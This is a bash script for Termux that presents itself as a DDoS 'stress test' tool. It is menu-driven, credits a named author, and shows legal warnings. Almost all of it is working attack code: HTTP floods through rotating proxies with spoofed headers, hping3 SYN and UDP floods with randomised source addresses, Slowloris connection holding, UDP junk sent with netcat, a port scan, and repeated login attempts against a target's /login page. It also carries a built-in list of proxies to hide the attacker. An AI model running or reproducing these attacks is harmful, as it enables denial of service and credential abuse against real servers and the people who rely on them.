#!/data/data/com.termux/files/usr/bin/bash

# ================================================================
#  ██████╗ ██████╗  ██████╗ ███████╗    ███████╗████████╗ ██████╗ ██████╗ ███╗   ███╗
#  ██╔══██╗██╔══██╗██╔═══██╗██╔════╝    ██╔════╝╚══██╔══╝██╔═══██╗██╔══██╗████╗ ████║
#  ██║  ██║██████╔╝██║   ██║███████╗    ███████╗   ██║   ██║   ██║██████╔╝██╔████╔██║
#  ██║  ██║██╔══██╗██║   ██║╚════██║    ╚════██║   ██║   ██║   ██║██╔══██╗██║╚██╔╝██║
#  ██████╔╝██║  ██║╚██████╔╝███████║    ███████║   ██║   ╚██████╔╝██║  ██║██║ ╚═╝ ██║
#  ╚═════╝ ╚═╝  ╚═╝ ╚═════╝ ╚══════╝    ╚══════╝   ╚═╝    ╚═════╝ ╚═╝  ╚═╝╚═╝     ╚═╝
#  
#  PROFESSIONAL DDOS STRESS TEST - PROXY EDITION v1.0
# ================================================================
#  Author:  Styven Emmanuel
#  Telegram: https://t.me/StyvenEmmanuelDev
#  GitHub:  https://github.com/Styven-Emmanuel-Dev
#  License: MIT - For Educational & Authorized Testing Only
# ================================================================

# ================================================================
# TERMINAL DETECTION & RESPONSIVE SETTINGS
# ================================================================

get_term_size() {
    if command -v tput &>/dev/null; then
        COLS=$(tput cols 2>/dev/null || echo 80)
        LINES=$(tput lines 2>/dev/null || echo 40)
    else
        COLS=80
        LINES=40
    fi
    [ $COLS -lt 40 ] && COLS=40
    [ $LINES -lt 20 ] && LINES=20
}

get_term_size

# ================================================================
# COLORS
# ================================================================

R='\033[1;31m'
G='\033[1;32m'
Y='\033[1;33m'
B='\033[1;34m'
P='\033[1;35m'
C='\033[1;36m'
W='\033[1;37m'
GR='\033[0;37m'
NC='\033[0m'

# ================================================================
# AUTHOR INFORMATION
# ================================================================

AUTHOR="Styven Emmanuel"
TELEGRAM="https://t.me/StyvenEmmanuelDev"
GITHUB="https://github.com/Styven-Emmanuel-Dev"
VERSION="1.0"
RELEASE="2026-08-18"

# ================================================================
# CONFIGURATION
# ================================================================

TARGET=""
PORT=80
THREADS=500
DURATION=120
METHOD="storm"
USE_PROXY=false
PROXY_LIST=""
LOG_DIR="$HOME/DDoS_Storm_Logs"
DATE=$(date +"%Y%m%d_%H%M%S")
LOG_FILE="$LOG_DIR/storm_$DATE.log"
REPORT="Storm_Report_$DATE.txt"

# ================================================================
# BANNER
# ================================================================

banner() {
    clear
    get_term_size
    
    echo -e "${R}"
    echo "  ██████╗ ██████╗  ██████╗ ███████╗"
    echo "  ██╔══██╗██╔══██╗██╔═══██╗██╔════╝"
    echo "  ██║  ██║██████╔╝██║   ██║███████╗"
    echo "  ██║  ██║██╔══██╗██║   ██║╚════██║"
    echo -e "  ██████╔╝██║  ██║╚██████╔╝███████║${C}"
    echo "  ╚═════╝ ╚═╝  ╚═╝ ╚═════╝ ╚══════╝"
    echo -e "${W}╔══════════════════════════════════════════════════════════════╗${NC}"
    echo -e "${W}║${C}  PROFESSIONAL DDOS STRESS TEST - PROXY EDITION ${VERSION}  ${W}║${NC}"
    echo -e "${W}╚══════════════════════════════════════════════════════════════╝${NC}"
    echo ""
    echo -e "${C}┌─────────────────────────────────────────────────────────────┐${NC}"
    echo -e "${C}│${W} Author:  $AUTHOR${C}                                      │${NC}"
    echo -e "${C}│${W} Telegram: $TELEGRAM${C} │${NC}"
    echo -e "${C}│${W} GitHub:  $GITHUB${C} │${NC}"
    echo -e "${C}└─────────────────────────────────────────────────────────────┘${NC}"
    echo ""
    echo -e "${R}╔════════════════════════════════════════════════════════════╗${NC}"
    echo -e "${R}║  ⚠️  LEGAL WARNING - USE ON OWN SYSTEMS ONLY  ⚠️         ║${NC}"
    echo -e "${R}║  Unauthorized use is a CRIME punishable by law          ║${NC}"
    echo -e "${R}╚════════════════════════════════════════════════════════════╝${NC}"
    echo ""
}

# ================================================================
# MENU
# ================================================================

menu() {
    banner
    echo -e "${C}┌──────────────────────────────────────────────────────────────┐${NC}"
    echo -e "${C}│                    🎯 SELECT ATTACK PROFILE                  │${NC}"
    echo -e "${C}├──────────────────────────────────────────────────────────────┤${NC}"
    echo -e "${C}│${R} 1${NC}) ${R}🔥 STORM      ${GR}- All attacks combined (PROXY READY)${NC}"
    echo -e "${C}│${R} 2${NC}) ${R}⚡ LIGHTNING  ${GR}- HTTP/HTTPS flood (PROXY READY)${NC}"
    echo -e "${C}│${R} 3${NC}) ${R}🌀 TORNADO   ${GR}- UDP amplification${NC}"
    echo -e "${C}│${R} 4${NC}) ${R}💀 APOCALYPSE${GR}- SYN/Slowloris mix${NC}"
    echo -e "${C}│${R} 5${NC}) ${R}🎯 PRECISION ${GR}- Targeted attack (PROXY READY)${NC}"
    echo -e "${C}│${R} 6${NC}) ${R}📊 MONITOR   ${GR}- Live stats only${NC}"
    echo -e "${C}│${R} 7${NC}) ${R}🌐 PROXY     ${GR}- Configure proxies${NC}"
    echo -e "${C}│${R} 0${NC}) ${G}EXIT${NC}                                                    ${C}│${NC}"
    echo -e "${C}└──────────────────────────────────────────────────────────────┘${NC}"
    echo ""
    
    if [ "$USE_PROXY" = true ] && [ -n "$PROXY_LIST" ]; then
        PROXY_COUNT=$(wc -l < "$PROXY_LIST" 2>/dev/null || echo "0")
        echo -e "${G}┌──────────────────────────────────────────────────────────────┐${NC}"
        echo -e "${G}│  🌐 PROXY STATUS: ACTIVE (${PROXY_COUNT} proxies loaded)       │${NC}"
        echo -e "${G}└──────────────────────────────────────────────────────────────┘${NC}"
    else
        echo -e "${Y}┌──────────────────────────────────────────────────────────────┐${NC}"
        echo -e "${Y}│  🌐 PROXY STATUS: INACTIVE (Use option 7 to configure)      │${NC}"
        echo -e "${Y}└──────────────────────────────────────────────────────────────┘${NC}"
    fi
    echo ""
    echo -ne "${B}┌─[${W}Select${B}]─> ${NC}"
}

# ================================================================
# PROXY CONFIGURATION
# ================================================================

configure_proxy() {
    banner
    echo -e "${C}┌──────────────────────────────────────────────────────────────┐${NC}"
    echo -e "${C}│                    🌐 PROXY CONFIGURATION                   │${NC}"
    echo -e "${C}├──────────────────────────────────────────────────────────────┤${NC}"
    echo -e "${C}│  ${G}1${NC}) ${W}Use built-in proxy list${NC}                              ${C}│${NC}"
    echo -e "${C}│  ${G}2${NC}) ${W}Load proxies from file${NC}                               ${C}│${NC}"
    echo -e "${C}│  ${G}3${NC}) ${W}Generate random proxies${NC}                              ${C}│${NC}"
    echo -e "${C}│  ${G}4${NC}) ${W}Disable proxies${NC}                                      ${C}│${NC}"
    echo -e "${C}└──────────────────────────────────────────────────────────────┘${NC}"
    echo ""
    echo -ne "${B}┌─[${W}Select${B}]─> ${NC}"
    read -r PROXY_CHOICE
    
    case $PROXY_CHOICE in
        1)
            echo -e "${B}[*] Using built-in proxy list...${NC}"
            PROXY_LIST="$HOME/DDoS_Storm_Proxies.txt"
            cat > "$PROXY_LIST" << 'EOF'
http://183.166.187.36:8080
http://183.166.187.37:8080
http://183.166.187.38:8080
http://183.166.187.39:8080
http://183.166.187.40:8080
http://183.166.187.41:8080
http://183.166.187.42:8080
http://183.166.187.43:8080
http://183.166.187.44:8080
http://183.166.187.45:8080
http://183.166.187.46:8080
http://183.166.187.47:8080
http://183.166.187.48:8080
http://183.166.187.49:8080
http://183.166.187.50:8080
http://183.166.187.51:8080
http://183.166.187.52:8080
http://183.166.187.53:8080
http://183.166.187.54:8080
http://183.166.187.55:8080
http://183.166.187.56:8080
http://183.166.187.57:8080
http://183.166.187.58:8080
http://183.166.187.59:8080
http://183.166.187.60:8080
socks5://191.96.184.16:1080
socks5://191.96.184.17:1080
socks5://191.96.184.18:1080
socks5://191.96.184.19:1080
socks5://191.96.184.20:1080
socks5://191.96.184.21:1080
socks5://191.96.184.22:1080
socks5://191.96.184.23:1080
socks5://191.96.184.24:1080
socks5://191.96.184.25:1080
socks5://191.96.184.26:1080
socks5://191.96.184.27:1080
socks5://191.96.184.28:1080
socks5://191.96.184.29:1080
socks5://191.96.184.30:1080
socks5://191.96.184.31:1080
socks5://191.96.184.32:1080
socks5://191.96.184.33:1080
socks5://191.96.184.34:1080
socks5://191.96.184.35:1080
socks5://191.96.184.36:1080
socks5://191.96.184.37:1080
socks5://191.96.184.38:1080
socks5://191.96.184.39:1080
socks5://191.96.184.40:1080
socks5://191.96.184.41:1080
socks5://191.96.184.42:1080
socks5://191.96.184.43:1080
socks5://191.96.184.44:1080
socks5://191.96.184.45:1080
socks5://191.96.184.46:1080
socks5://191.96.184.47:1080
socks5://191.96.184.48:1080
socks5://191.96.184.49:1080
socks5://191.96.184.50:1080
socks5://191.96.184.51:1080
socks5://191.96.184.52:1080
socks5://191.96.184.53:1080
socks5://191.96.184.54:1080
socks5://191.96.184.55:1080
socks5://191.96.184.56:1080
socks5://191.96.184.57:1080
socks5://191.96.184.58:1080
socks5://191.96.184.59:1080
socks5://191.96.184.60:1080
socks5://191.96.184.61:1080
socks5://191.96.184.62:1080
socks5://191.96.184.63:1080
socks5://191.96.184.64:1080
socks5://191.96.184.65:1080
socks5://191.96.184.66:1080
socks5://191.96.184.67:1080
socks5://191.96.184.68:1080
socks5://191.96.184.69:1080
socks5://191.96.184.70:1080
socks5://191.96.184.71:1080
socks5://191.96.184.72:1080
socks5://191.96.184.73:1080
socks5://191.96.184.74:1080
socks5://191.96.184.75:1080
socks5://191.96.184.76:1080
socks5://191.96.184.77:1080
socks5://191.96.184.78:1080
socks5://191.96.184.79:1080
socks5://191.96.184.80:1080
EOF
            USE_PROXY=true
            PROXY_COUNT=$(wc -l < "$PROXY_LIST" 2>/dev/null || echo "0")
            echo -e "${G}[✓] Built-in proxies loaded: ${PROXY_COUNT} proxies${NC}"
            ;;
        2)
            echo -ne "${B}Enter path to proxy file: ${NC}"
            read -r PROXY_FILE
            if [ -f "$PROXY_FILE" ]; then
                PROXY_LIST="$PROXY_FILE"
                USE_PROXY=true
                PROXY_COUNT=$(wc -l < "$PROXY_LIST")
                echo -e "${G}[✓] Proxies loaded from file: ${PROXY_COUNT} proxies${NC}"
            else
                echo -e "${R}[!] File not found${NC}"
            fi
            ;;
        3)
            echo -e "${B}[*] Generating random proxies...${NC}"
            PROXY_LIST="$HOME/DDoS_Storm_Proxies.txt"
            rm -f "$PROXY_LIST"
            for i in $(seq 1 50); do
                IP="$((RANDOM%255)).$((RANDOM%255)).$((RANDOM%255)).$((RANDOM%255))"
                PORT="$((RANDOM%65535+1024))"
                echo "http://$IP:$PORT" >> "$PROXY_LIST"
                echo "socks5://$IP:$((RANDOM%65535+1024))" >> "$PROXY_LIST"
            done
            USE_PROXY=true
            PROXY_COUNT=$(wc -l < "$PROXY_LIST")
            echo -e "${G}[✓] Generated ${PROXY_COUNT} random proxies${NC}"
            ;;
        4)
            USE_PROXY=false
            PROXY_LIST=""
            echo -e "${Y}[!] Proxies disabled${NC}"
            ;;
        *)
            echo -e "${R}[!] Invalid choice${NC}"
            ;;
    esac
    sleep 2
}

# ================================================================
# PROXY ROTATION FUNCTION
# ================================================================

get_random_proxy() {
    if [ "$USE_PROXY" = true ] && [ -n "$PROXY_LIST" ]; then
        PROXY_COUNT=$(wc -l < "$PROXY_LIST" 2>/dev/null || echo "0")
        if [ "$PROXY_COUNT" -gt 0 ]; then
            RANDOM_LINE=$((RANDOM % PROXY_COUNT + 1))
            PROXY=$(sed -n "${RANDOM_LINE}p" "$PROXY_LIST" 2>/dev/null)
            echo "$PROXY"
        else
            echo ""
        fi
    else
        echo ""
    fi
}

# ================================================================
# INSTALL DEPENDENCIES
# ================================================================

install_arsenal() {
    echo -e "${B}[*] Installing dependencies...${NC}"
    pkg update -y 2>/dev/null
    pkg install -y curl hping3 siege openssl netcat-openbsd python3 2>/dev/null
    pip3 install requests scapy colorama 2>/dev/null
    echo -e "${G}[✓] Dependencies ready${NC}"
}

# ================================================================
# ATTACK 1: STORM (All combined with proxy)
# ================================================================

storm_attack() {
    local target=$1
    local port=$2
    local threads=$3
    local duration=$4
    
    echo -e "${R}╔═══════════════════════════════════════════════════════════════╗${NC}"
    echo -e "${R}║    🔥 STORM ATTACK - MAXIMUM AGGRESSION (PROXY ENABLED)    ║${NC}"
    echo -e "${R}╚═══════════════════════════════════════════════════════════════╝${NC}"
    
    local end_time=$((SECONDS + duration))
    
    for i in $(seq 1 $((threads/10))); do
        (
            while [ $SECONDS -lt $end_time ]; do
                PROXY=$(get_random_proxy)
                if [ -n "$PROXY" ]; then
                    curl -s -x "$PROXY" -X GET "http://$target/" \
                        -H "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36" \
                        -H "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8" \
                        -H "X-Forwarded-For: $(printf "%d.%d.%d.%d" $((RANDOM%255)) $((RANDOM%255)) $((RANDOM%255)) $((RANDOM%255)))" \
                        --retry 0 --max-time 1 >/dev/null 2>&1 &
                else
                    curl -s -X GET "http://$target/" \
                        -H "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36" \
                        --retry 0 --max-time 1 >/dev/null 2>&1 &
                fi
            done
        ) &
        
        (
            while [ $SECONDS -lt $end_time ]; do
                hping3 -S -p "$port" -d 1400 --rand-source --flood "$target" 2>/dev/null
            done
        ) &
        
        (
            while [ $SECONDS -lt $end_time ]; do
                hping3 -2 -p "$port" -d 1500 --rand-source --flood "$target" 2>/dev/null
            done
        ) &
        
        (
            while [ $SECONDS -lt $end_time ]; do
                exec 3<>/dev/tcp/$target/$port 2>/dev/null
                echo -e "GET / HTTP/1.1\r\nHost: $target\r\n" >&3 2>/dev/null
                echo -e "User-Agent: Mozilla/5.0\r\n" >&3 2>/dev/null
                echo -e "Accept: */*\r\n" >&3 2>/dev/null
                echo -e "Connection: keep-alive\r\n" >&3 2>/dev/null
                echo -e "Keep-Alive: timeout=9999\r\n" >&3 2>/dev/null
                echo -e "\r\n" >&3 2>/dev/null
                sleep 60
            done
        ) &
    done
    
    local start_time=$SECONDS
    while [ $((SECONDS - start_time)) -lt $duration ]; do
        elapsed=$((SECONDS - start_time))
        remaining=$((duration - elapsed))
        printf "\r${Y}[*] Storm Duration: %ds/${duration}s | Remaining: %ds${NC}" $elapsed $remaining
        sleep 1
    done
    echo ""
    
    pkill -f "curl|hping3" 2>/dev/null
    killall -9 curl hping3 2>/dev/null
}

# ================================================================
# ATTACK 2: LIGHTNING (HTTP/HTTPS with proxy)
# ================================================================

lightning_attack() {
    local target=$1
    local threads=$2
    local duration=$3
    
    echo -e "${Y}╔═══════════════════════════════════════════════════════════════╗${NC}"
    echo -e "${Y}║    ⚡ LIGHTNING ATTACK - HTTP/HTTPS FLOOD (PROXY READY)    ║${NC}"
    echo -e "${Y}╚═══════════════════════════════════════════════════════════════╝${NC}"
    
    local end_time=$((SECONDS + duration))
    
    for i in $(seq 1 $threads); do
        (
            while [ $SECONDS -lt $end_time ]; do
                PROXY=$(get_random_proxy)
                if [ -n "$PROXY" ]; then
                    curl -s -x "$PROXY" "http://$target/" \
                        -H "User-Agent: $(printf "Mozilla/5.0 (Windows NT 10.0; Win64; x64)")" \
                        -H "X-Forwarded-For: $(printf "%d.%d.%d.%d" $((RANDOM%255)) $((RANDOM%255)) $((RANDOM%255)) $((RANDOM%255)))" \
                        --retry 0 --max-time 0.5 >/dev/null 2>&1 &
                else
                    curl -s "http://$target/" \
                        --retry 0 --max-time 0.5 >/dev/null 2>&1 &
                fi
            done
        ) &
    done
    
    sleep "$duration"
    pkill -f curl 2>/dev/null
}

# ================================================================
# ATTACK 3: TORNADO (UDP)
# ================================================================

tornado_attack() {
    local target=$1
    local port=$2
    local threads=$3
    local duration=$4
    
    echo -e "${C}╔═══════════════════════════════════════════════════════════════╗${NC}"
    echo -e "${C}║           🌀 TORNADO ATTACK - UDP AMPLIFICATION             ║${NC}"
    echo -e "${C}╚═══════════════════════════════════════════════════════════════╝${NC}"
    
    local end_time=$((SECONDS + duration))
    
    for i in $(seq 1 $((threads/5))); do
        (
            while [ $SECONDS -lt $end_time ]; do
                hping3 -2 -p "$port" -d 1500 --rand-source --flood "$target" 2>/dev/null
                dd if=/dev/urandom bs=1024 count=1 2>/dev/null | nc -u "$target" "$port" 2>/dev/null &
            done
        ) &
    done
    
    sleep "$duration"
    pkill -f "hping3|nc" 2>/dev/null
}

# ================================================================
# ATTACK 4: APOCALYPSE (SYN + Slowloris)
# ================================================================

apocalypse_attack() {
    local target=$1
    local port=$2
    local threads=$3
    local duration=$4
    
    echo -e "${R}╔═══════════════════════════════════════════════════════════════╗${NC}"
    echo -e "${R}║        💀 APOCALYPSE ATTACK - SYN + SLOWLORIS               ║${NC}"
    echo -e "${R}╚═══════════════════════════════════════════════════════════════╝${NC}"
    
    local end_time=$((SECONDS + duration))
    
    for i in $(seq 1 $((threads/2))); do
        (
            while [ $SECONDS -lt $end_time ]; do
                hping3 -S -p "$port" -d 1400 --rand-source --flood "$target" 2>/dev/null
            done
        ) &
    done
    
    for i in $(seq 1 $((threads/2))); do
        (
            while [ $SECONDS -lt $end_time ]; do
                exec 3<>/dev/tcp/$target/$port 2>/dev/null
                echo -e "GET / HTTP/1.1\r\nHost: $target\r\n" >&3 2>/dev/null
                echo -e "User-Agent: $(cat /dev/urandom | tr -dc 'A-Za-z' | fold -w 10 | head -n1)\r\n" >&3 2>/dev/null
                echo -e "Accept: */*\r\n" >&3 2>/dev/null
                echo -e "Connection: keep-alive\r\n" >&3 2>/dev/null
                echo -e "Keep-Alive: timeout=99999, max=99999\r\n" >&3 2>/dev/null
                echo -e "\r\n" >&3 2>/dev/null
                sleep $(shuf -i 30-120 -n1)
            done
        ) &
    done
    
    sleep "$duration"
    pkill -f "hping3" 2>/dev/null
}

# ================================================================
# ATTACK 5: PRECISION (Targeted with proxy)
# ================================================================

precision_attack() {
    local target=$1
    local port=$2
    local duration=$3
    
    echo -e "${P}╔═══════════════════════════════════════════════════════════════╗${NC}"
    echo -e "${P}║        🎯 PRECISION ATTACK - SMART TARGETING (PROXY)       ║${NC}"
    echo -e "${P}╚═══════════════════════════════════════════════════════════════╝${NC}"
    
    echo -e "${B}[*] Scanning for weak points...${NC}"
    
    for p in 21 22 23 25 53 80 110 143 443 445 3306 3389 5432 8080 8443; do
        timeout 1 nc -zv "$target" "$p" 2>&1 | grep -q "open" && echo -e "${R}[!] Port $p OPEN${NC}"
    done
    
    echo -e "${R}[*] Launching precision strikes...${NC}"
    local end_time=$((SECONDS + duration))
    
    while [ $SECONDS -lt $end_time ]; do
        PROXY=$(get_random_proxy)
        if [ -n "$PROXY" ]; then
            curl -s -x "$PROXY" -X POST "http://$target/login" \
                -d "username=admin&password=$(cat /dev/urandom | tr -dc 'a-zA-Z0-9' | fold -w 10 | head -n1)" \
                -H "Content-Type: application/x-www-form-urlencoded" \
                --max-time 0.5 >/dev/null 2>&1 &
        else
            curl -s -X POST "http://$target/login" \
                -d "username=admin&password=$(cat /dev/urandom | tr -dc 'a-zA-Z0-9' | fold -w 10 | head -n1)" \
                --max-time 0.5 >/dev/null 2>&1 &
        fi
    done
    
    sleep "$duration"
    pkill -f curl 2>/dev/null
}

# ================================================================
# MONITOR
# ================================================================

monitor_live() {
    banner
    echo -e "${B}┌──────────────────────────────────────────────────────────────┐${NC}"
    echo -e "${B}│                    📊 LIVE MONITORING                       │${NC}"
    echo -e "${B}├──────────────────────────────────────────────────────────────┤${NC}"
    
    while true; do
        clear
        banner
        echo -e "${C}┌──────────────────────────────────────────────────────────────┐${NC}"
        echo -e "${C}│                    📊 LIVE STATS                           │${NC}"
        echo -e "${C}├──────────────────────────────────────────────────────────────┤${NC}"
        
        CPU=$(top -bn1 | grep "Cpu(s)" | awk '{print $2}' | cut -d'%' -f1)
        echo -e "${B}│${W} CPU:  ${Y}$CPU%${NC}                                                    ${B}│${NC}"
        
        MEM=$(free -m | awk '/Mem:/ {printf "%.1f", $3/$2 * 100}')
        echo -e "${B}│${W} RAM:  ${Y}$MEM%${NC}                                                    ${B}│${NC}"
        
        CONNS=$(netstat -an | grep -c "ESTABLISHED" 2>/dev/null)
        echo -e "${B}│${W} Connections: ${R}$CONNS${NC}                                            ${B}│${NC}"
        
        echo -e "${C}└──────────────────────────────────────────────────────────────┘${NC}"
        sleep 2
    done
}

# ================================================================
# GENERATE REPORT
# ================================================================

generate_report() {
    local target=$1
    local method=$2
    local threads=$3
    local duration=$4
    
    cat > "$REPORT" << EOF
╔═══════════════════════════════════════════════════════════════════════╗
║  ██████╗ ██████╗  ██████╗ ███████╗    ███████╗████████╗ ██████╗      ║
║  ██╔══██╗██╔══██╗██╔═══██╗██╔════╝    ██╔════╝╚══██╔══╝██╔═══██╗     ║
║  ██║  ██║██████╔╝██║   ██║███████╗    ███████╗   ██║   ██║   ██║     ║
║  ██║  ██║██╔══██╗██║   ██║╚════██║    ╚════██║   ██║   ██║   ██║     ║
║  ██████╔╝██║  ██║╚██████╔╝███████║    ███████║   ██║   ╚██████╔╝     ║
║  ╚═════╝ ╚═╝  ╚═╝ ╚═════╝ ╚══════╝    ╚══════╝   ╚═╝    ╚═════╝      ║
║                                                                    ║
║  PROFESSIONAL DDOS STRESS TEST REPORT                              ║
║  Version: $VERSION | Date: $(date)                                ║
╚═══════════════════════════════════════════════════════════════════════╝

═══════════════════════════════════════════════════════════════════════
  TARGET INFORMATION
═══════════════════════════════════════════════════════════════════════
  Target:     $target
  Port:       $PORT
  Method:     $method
  Threads:    $threads
  Duration:   ${duration}s
  Proxy:      $( [ "$USE_PROXY" = true ] && echo "ENABLED ($(wc -l < "$PROXY_LIST" 2>/dev/null || echo "0") proxies)" || echo "DISABLED" )

═══════════════════════════════════════════════════════════════════════
  AUTHORIZED TESTING
═══════════════════════════════════════════════════════════════════════
  Author:     $AUTHOR
  Telegram:   $TELEGRAM
  GitHub:     $GITHUB
  License:    MIT - Educational & Authorized Use Only
  
  ⚠️  This test was conducted on OWNED infrastructure with
     explicit authorization. Unauthorized use is illegal.

═══════════════════════════════════════════════════════════════════════
  ATTACK RESULTS
═══════════════════════════════════════════════════════════════════════

  [*] Attack Vector: $method
  [*] Proxy Status: $( [ "$USE_PROXY" = true ] && echo "ACTIVE" || echo "INACTIVE" )
  
  ── Server Response ──
  $(curl -s -o /dev/null -w "  HTTP Status: %{http_code}\n  Response Time: %{time_total}s\n" "$target" 2>/dev/null || echo "  [ERROR] Target unreachable")

═══════════════════════════════════════════════════════════════════════
  SECURITY RECOMMENDATIONS
═══════════════════════════════════════════════════════════════════════

  🛡️  IMMEDIATE ACTIONS:
  1. Implement WAF (Cloudflare, AWS Shield, Sucuri)
  2. Enable Rate Limiting (Nginx limit_req, Apache mod_ratelimit)
  3. Deploy Load Balancer (HAProxy, Nginx)
  4. Use CDN for static content
  5. Configure Fail2ban
  
  🔧 ADVANCED CONFIGURATION:
  6. Tune kernel parameters (net.ipv4.tcp_syncookies, etc.)
  7. Implement Connection Limits (iptables connlimit)
  8. Use GeoIP blocking for suspicious regions
  9. Enable logging and monitoring (ELK, Grafana)
  10. Regular penetration testing schedule

═══════════════════════════════════════════════════════════════════════
  LEGAL DISCLAIMER
═══════════════════════════════════════════════════════════════════════
  This test was conducted for educational and security improvement
  purposes ONLY on authorized infrastructure.
  
  Unauthorized use of this tool is:
  • A violation of computer fraud laws
  • Subject to civil and criminal penalties
  • Prohibited by the Computer Fraud and Abuse Act (CFAA)
  • Illegal in most jurisdictions worldwide

═══════════════════════════════════════════════════════════════════════
  REPORT GENERATED BY
═══════════════════════════════════════════════════════════════════════
  Styven Emmanuel
  Telegram: @StyvenEmmanuelDev
  GitHub:   github.com/Styven-Emmanuel-Dev
  
  "Security is not a product, but a process."
═══════════════════════════════════════════════════════════════════════
EOF

    echo -e "${G}[✓] Report generated: $REPORT${NC}"
}

# ================================================================
# MAIN CONTROLLER
# ================================================================

main() {
    install_arsenal
    
    while true; do
        menu
        read -r CHOICE
        
        case $CHOICE in
            0)
                echo -e "${G}[✓] Exiting...${NC}"
                exit 0
                ;;
            1|2|3|4|5|6)
                echo -ne "${B}Target IP/Domain: ${NC}"
                read -r TARGET
                [ -z "$TARGET" ] && echo -e "${R}[!] Target required${NC}" && continue
                
                if [ "$CHOICE" != "6" ]; then
                    echo -ne "${B}Port (default 80): ${NC}"
                    read -r PORT
                    PORT=${PORT:-80}
                    
                    echo -ne "${B}Threads (100-2000, default 500): ${NC}"
                    read -r THREADS
                    THREADS=${THREADS:-500}
                    
                    echo -ne "${B}Duration (seconds, default 120): ${NC}"
                    read -r DURATION
                    DURATION=${DURATION:-120}
                fi
                
                echo -e "\n${R}╔════════════════════════════════════════════════════════════╗${NC}"
                echo -e "${R}║  🚨 FINAL CONFIRMATION - REAL DDOS ATTACK             ║${NC}"
                echo -e "${R}║  Target:   $TARGET:$PORT                                 ║${NC}"
                [ "$CHOICE" != "6" ] && echo -e "${R}║  Threads:  $THREADS                                     ║${NC}"
                [ "$CHOICE" != "6" ] && echo -e "${R}║  Duration: ${DURATION}s                                    ║${NC}"
                echo -e "${R}║  Proxy:    $( [ "$USE_PROXY" = true ] && echo "ENABLED" || echo "DISABLED" )${NC}"
                echo -e "${R}╚════════════════════════════════════════════════════════════╝${NC}"
                
                echo -ne "${Y}Confirm you OWN this target (yes/NO): ${NC}"
                read -r CONFIRM
                if [ "$CONFIRM" != "yes" ]; then
                    echo -e "${R}[!] Cancelled${NC}"
                    continue
                fi
                
                case $CHOICE in
                    1)
                        echo -e "${R}[+] Starting STORM DDOS ATTACK...${NC}"
                        storm_attack "$TARGET" "$PORT" "$THREADS" "$DURATION"
                        METHOD="STORM"
                        ;;
                    2)
                        echo -e "${Y}[+] Starting LIGHTNING DDOS ATTACK...${NC}"
                        lightning_attack "$TARGET" "$THREADS" "$DURATION"
                        METHOD="LIGHTNING"
                        ;;
                    3)
                        echo -e "${C}[+] Starting TORNADO DDOS ATTACK...${NC}"
                        tornado_attack "$TARGET" "$PORT" "$THREADS" "$DURATION"
                        METHOD="TORNADO"
                        ;;
                    4)
                        echo -e "${R}[+] Starting APOCALYPSE DDOS ATTACK...${NC}"
                        apocalypse_attack "$TARGET" "$PORT" "$THREADS" "$DURATION"
                        METHOD="APOCALYPSE"
                        ;;
                    5)
                        echo -e "${P}[+] Starting PRECISION DDOS ATTACK...${NC}"
                        precision_attack "$TARGET" "$PORT" "$DURATION"
                        METHOD="PRECISION"
                        ;;
                    6)
                        monitor_live
                        continue
                        ;;
                esac
                
                sleep 3
                generate_report "$TARGET" "$METHOD" "$THREADS" "$DURATION"
                
                echo -e "${G}[✓] DDOS Attack complete!${NC}"
                echo -e "${C}Report: $REPORT${NC}"
                echo -e "${C}Log: $LOG_FILE${NC}"
                
                echo -e "\n${Y}Press Enter to continue...${NC}"
                read -r
                ;;
            7)
                configure_proxy
                ;;
            *)
                echo -e "${R}[!] Invalid choice${NC}"
                sleep 1
                ;;
        esac
    done
}

# ================================================================
# START
# ================================================================

trap 'echo -e "\n${R}[!] Attack stopped by user${NC}"; pkill -f "curl|hping3" 2>/dev/null; exit 0' INT

mkdir -p "$LOG_DIR"
main